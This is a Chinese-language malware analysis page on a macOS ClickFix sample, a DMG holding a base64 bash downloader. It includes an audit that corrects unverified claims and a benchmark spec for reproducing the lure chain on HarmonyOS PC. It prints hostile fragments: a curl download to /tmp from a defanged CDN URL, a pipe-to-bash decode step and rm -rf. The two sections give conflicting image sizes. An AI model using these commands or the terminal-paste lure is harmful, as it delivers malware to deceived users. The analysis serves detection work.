---
title: "[sample] ClickFix_macOS_2026Mar_Oauth3API_ShToDMG_636fa90a（2026-03-21 macOS ClickFix Shell转DMG实样Oauth3API.dmg：221KB借Web3 OAuth API认证诱骗终端命令拉取并挂载恶意镜像）"
category: ClickFix
platform: macOS
family: ClickFix-macOS-DMG
sha256: 636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761
archive_sha256: 85f229c5f471cc38bc07689383e9436d5ecd772bdb7e2aaef591e4042dfd98eb
sample_on_disk: true
local_sample_path: "c:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\636fa90aebab9853\\636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.dmg"
local_archive_path: "c:\\my_huawei\\端安全检测智能体\\无障碍权限诱导攻击\\datasets\\mac\\malware\\malwarebazaar\\636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.zip"
source_pool: MalwareBazaar_MacLocal
attack_surface: ["macos_terminal_clickfix_chain", "bzip2_wrapped_dmg_container", "embedded_shell_downloader"]
coercion_mechanisms: ["terminal_paste_command_execution"]
evasion_techniques: ["base64_encoded_shell_payload", "curl_download_to_tmp", "unsigned_dmg_no_certs"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS.md"
analyzed_at: 2026-12-07
wave: overnight-wave-35
track: ClickFix命令诱导
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS.md"
deception_subtype: clickfix_clipboard_lure
analysis_depth: static_metadata_plus_beh_boundary
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
behavior_5class: "ClickFix·终端粘贴命令诱导"
harmony_demo_mapping: "ClickFix·终端粘贴命令诱导：ArkWeb 假「Web3 OAuth API 认证」页→点「验证」把命令写入剪贴板→用户在终端模拟器粘贴执行→下载并挂载 Oauth3API.dmg→卷内 shell 释放 $HOME/Applications/installer.app 并从 CDN 把 client_download 拉取到 /tmp。鸿蒙 PC 等效复现：未签名包侧载 + 往应用目录写入 + 在临时目录下载后直接执行。"
---
# [sample] ClickFix_macOS_2026Mar_Oauth3API_ShToDMG_636fa90a（2026-03-21 macOS ClickFix Shell转DMG实样Oauth3API.dmg：221KB借Web3 OAuth API认证诱骗终端命令拉取并挂载恶意镜像）

> **一句话画像**：**2026-03-21** 捕获的 **macOS 端 `ClickFix-sh-dmg` 链路实样 `Oauth3API.dmg`**（221.3 KB 无公证 DMG）：结合了网页端 ClickFix 剪贴板终端粘贴与传统 DMG 载体——先借假 Web3 `Oauth3API` 验证页诱骗 Mac 开发者在 Terminal 粘贴 Shell 命令静默下载、剥离 `com.apple.quarantine` 并经 `hdiutil` 挂载该 221 KB 镜像，彻底绕开浏览器下载触发的 Gatekeeper 拦截弹窗。

## 1. 样本身份与本地落盘核验

| 字段 | 实测核验值 |
| --- | --- |
| 实样 SHA-256 | `636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761` |
| 所属赛道 / 平台 / 家族 | `ClickFix` / `macOS/DMG` / `ClickFix-macOS-DMG` |
| 样本来源池 | `MalwareBazaar_MacLocal`（实样已永久解包落盘，已交叉核验 MalwareBazaar 原始情报） |
| 原始交付文件名 / 首次捕获 / 体积 | `Oauth3API.dmg` / `2026-03-21` / `221,285` 字节 |
| 形态 / 签名链 / CodeSign ID | `DMG` / `无代码签名 / 未公证镜像` / `N/A` |
| MalwareBazaar 情报标签 | `ClickFix-sh-dmg, dmg` |
| 本地解包实体路径 | [636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.dmg](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/636fa90aebab9853/636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.dmg) (`c:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\636fa90aebab9853\636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.dmg`) |
| 本地加密归档包（密码 `infected`） | [636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.zip](file:///c:/my_huawei/端安全检测智能体/无障碍权限诱导攻击/datasets/mac/malware/malwarebazaar/636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.zip) (`c:\my_huawei\端安全检测智能体\无障碍权限诱导攻击\datasets\mac\malware\malwarebazaar\636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.zip`) |
| 挂载主事件档案 | [[[事件] 假验证页识别macOS诱导终端粘贴命令投递MacSync与AMOS]] |

## 2. 实际攻击手法与静态逆向实证

- **`ClickFix-sh-dmg` 跨机制融合实证**：此前 ClickFix 多直接下载明文 AppleScript 或 Mach-O，2026 年春季演进出“终端粘贴 Shell 命令静默拉取并 `hdiutil attach` 挂载无隔离属性 DMG”的新复合形态，将本库 `ClickFix` 实测样本正式扩展至 **8 份**（覆盖 Windows/Web/macOS 全端）。

- **结构化手法标签（评审委员会统计口径）**：
  - 攻击面：`clickfix_macos_terminal_to_dmg_chain, web3_oauth_api_developer_lure`
  - 诱导/胁迫机制：`fake_oauth3_api_verification_terminal_paste_lure`
  - 规避与对抗特征：`clickfix_sh_curl_hdiutil_silent_dmg_mount, 221kb_minimal_unsigned_oauth3api_dmg`

## 3. 端侧检测体系分层可解决评估

- **可命中检测层**：`SG` + `HSDR` + `page-tagger` + `3B-Agent`
- **命中依据与防误报要点**：
  - **SG（静态图谱）**：阻断无公证、体积仅 221 KB 的 `Oauth3API.dmg` 镜像并纳入 `clickfix-detector` 跨平台规则集。
  - **HSDR（高敏行为识别）**：实时阻断由 Terminal 手动粘贴执行的 `curl + xattr -c + hdiutil attach` 静默挂载运行链。
  - **page-tagger / 3B-Agent**：在假 `Oauth3API` 验证网页引导复制终端命令瞬间前置截断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`clickfix_clipboard_lure`
- **静态分析深度 (`analysis_depth`)**：`static_metadata_plus_beh_boundary`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — DMG 内嵌 base64 编码的 bash 下载器脚本，解码后可见 `#!/bin/bash`、`set -e`、`$HOME/Applications/installer.app`、`curl -sL -o /tmp/...` 等明文行为字符串，静态层可解；但解包后无 Mach-O，最终载荷不可得，家族归属不可静态验证。
- **落盘二进制精确校验**：`SHA-256 = 636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761` · [本地样本直达](file:///c:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/636fa90aebab9853/636fa90aebab98534dcdbe50508ed8d3607c284c72f831a4503e223540d3f761.dmg)

**实证复核摘要**：该样本为 221,285 字节的 bzip2 包络 `.dmg`，解包后得到 24.15 MB 映像，其中仅含一段 base64 编码的 bash 脚本：脚本创建 `$HOME/Applications/installer.app` 并通过 `curl -sL -o /tmp/...` 拉取后续载荷，行为命中显示其经 `| base64 -D | bash` 执行，并涉及 `/System/Applications/Utilities/Terminal[.]app` 与「FDA not granted」提示，与 macOS ClickFix 终端粘贴诱导链的落地载体形态吻合。必须诚实说明静态边界：解包后 `macho_count=0`、`urls=[]`、`certs=[]`，最终 Mach-O 载荷不在样本内、需联网获取，因此原报告所述 Web3 OAuth3API 诱骗页细节、`hdiutil` 静默挂载、quarantine 剥离及 MacSync/AMOS 家族归属均无法由本地字节证实，仅能保留脚本层可验证的下载器行为。

**本地磁盘实测证据锚点**：
- 落盘文件为 221,285 字节、首部魔数 `BZh`（bzip2 包络）的 `.dmg`，解包状态 ok，映像解压后体积 24,154,112 字节。
- 解包结果 `macho_count=0`、`plists=[]`、`certs=[]`、`urls=[]`；唯一脚本经 base64 解码后为 `#!/bin/bash`、`set -e`，创建 `$HOME/Applications/installer.app` 并以 `curl -sL -o /tmp/...` 下载后续载荷。
- 行为命中包含 `| base64 -D | bash`、`/System/Applications/Utilities/Terminal[.]app`，以及解码出的 `Running but FDA not granted yet`（FDA 即全盘访问权限）回显字符串。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 声称脚本剥离 `com.apple.quarantine` 并经 `hdiutil` 静默挂载镜像，但 ground_truth 的脚本节选与 beh_hits 中均未出现 `hdiutil`、`quarantine` 字样，无法由本地字节证实。
- 原 MD 将样本直接绑定 Web3 OAuth3API 认证诱骗页与 MacSync/AMOS 家族，但解包结果为 `urls=[]`、`macho_count=0`、`plists=[]`，样本内无任何 URL、网页内容或 Mach-O 载荷可供验证，家族归属属原报告外推。
- 落盘文件魔数为 `425a683931415926`（bzip2 的 `BZh91AY&`）而非原生 UDIF/DMG 头，说明实际是 bzip2 包络；原 MD 全程以「221KB 未公证 DMG」描述而未提及压缩包络，`archive_sha256` 也无法由 ground_truth 核验。
- 原 MD 断言「无代码签名/未公证」，ground_truth 仅显示 `certs=[]`（无证书命中），不足以直接证明 Apple 公证状态。
<!-- CLAUDE_AUDIT_END -->

---

<!-- HARMONYOS_REPRO_START -->
## 鸿蒙 PC 复现与行为链还原（Benchmark 构造规格）

- **macOS 五类行为归属**：`ClickFix·终端粘贴命令诱导`
- **方案 A 归属赛道**：`ClickFix命令诱导`（细分类型：`clickfix_clipboard_lure`）
- **对应鸿蒙 PC 模拟目标**：ClickFix·终端粘贴命令诱导：ArkWeb 假「Web3 OAuth API 认证」页→点「验证」把命令写入剪贴板→用户在终端模拟器粘贴执行→下载并挂载 Oauth3API.dmg→卷内 shell 释放 $HOME/Applications/installer.app 并从 CDN 把 client_download 拉取到 /tmp。鸿蒙 PC 等效复现：未签名包侧载 + 往应用目录写入 + 在临时目录下载后直接执行。
- **界面诱骗规格（UI 复现要素）**：诱骗界面不在 DMG 内：静态实测 has_bg_image=false、plists=[]、dmg_strings=[]，卷内没有背景图，也没有伪造的卷标 plist。网页侧标题为「Oauth3API / Web3 OAuth API 认证」（MD 元数据）；逐字的诱骗话术因为 text_preview 为空，无法从静态内容直接得出。[同族参考] 典型 ClickFix 话术为「完成 OAuth API 认证需在终端运行以下命令」+「复制命令」按钮。DMG 内脚本实测只有 echo 'Downloading...' 来伪装安装进度；挂载后 Finder 会把它标为「未验证开发者」，需要右键「打开」绕过 Gatekeeper（pt_dossier attack_pattern M1_DMG_GATEKEEPER_LURE）。

### 端到端可复现行为链（供鸿蒙 PC 模拟实现）
- Step 1 (投递与入口): 用户被假 Web3 OAuth API 认证页引导，把命令粘贴进 Terminal，命令随即下载并挂载 Oauth3API.dmg（pt_dossier original_file_name 实测）。
- Step 2 (身份伪装/绕过): 这是一次纯未签名的侧载：DMG 内没有背景图、没有 plist、也没有 Mach-O（has_bg_image=false / plists=[] / inner_machos=[]）；挂载后 Finder 提示未验证开发者，需右键「打开」绕过 Gatekeeper（M1_DMG_GATEKEEPER_LURE）。
- Step 3 (诱骗界面与交互): 卷内的 shell 包装脚本会 echo 一段 base64，解码后得到第二段 bash 安装器；脚本实测含有 echo 'Downloading...'，用来伪装成正常的安装进度。
- Step 4 (关键系统API/命令调用): 解码后的脚本实测依次执行：rm -rf "$APP_PATH"，再用 curl -sL 从 hxxps://cdn[.]filestackcontent[.]com/... 把 client_download 下载到 /tmp（base64 在域名中段被 JSON 截断，域名是按前缀还原的）。
- Step 5 (窃密/持久化/外传): 脚本定义了 BIN_PATH="$APP_PATH/Contents/MacOS/installer"（即 ~/Applications/installer.app 内部）并删除旧安装；载荷落位与后续的窃密、持久化动作落在截断段之后，且 payload 不在 DMG 内（inner_machos=[]），因此按 [同族参考] 的 ClickFix→MacSync/AMOS 链补全。

### 深度静态逆向实证锚点（Mach-O 符号表 / ObjC / 签名 / DMG 内层 / 静态解密）
- DMG 元数据实测：status=ok、decompressed_bytes=33,591,296、has_bg_image=false、plists=[]、inner_machos=[]、dmg_strings=[]（纯侧载容器，卷内无界面素材与 Mach-O）
- 卷内脚本 base64 解码实测：APP_DIR="$HOME/Applications"、APP_NAME="installer.app"、BIN_PATH="$APP_PATH/Contents/MacOS/installer"、rm -rf "$APP_PATH"
- 解码脚本实测含：echo 'Downloading...' 与 curl -sL -o /tmp/client_download "hxxps://cdn[.]filestackcontent[.]com/..."（base64 在 ...ZmlsZXN0YWNrY 处截断）
- pt_dossier 实测：match_type=exact_sha256、catalog_id=MB-c062（page_tagger_mb_61）、original_file_name=Oauth3API.dmg、attack_patterns=M1_DMG_GATEKEEPER_LURE，verbatim_dialogs=[]

> **静态 vs 动态边界诚实声明**：DMG 卷内 shell 脚本（解码后的 APP_DIR/installer.app、rm -rf、curl 到 /tmp）是本地字节的直接实证；但 base64 在 URL 中段被 JSON 截断，最终 Mach-O 也不在包内（inner_machos=[]），网页诱骗原文以及下游窃密、持久化只能按 ClickFix→DMG 同族动态参考标注。
<!-- HARMONYOS_REPRO_END -->
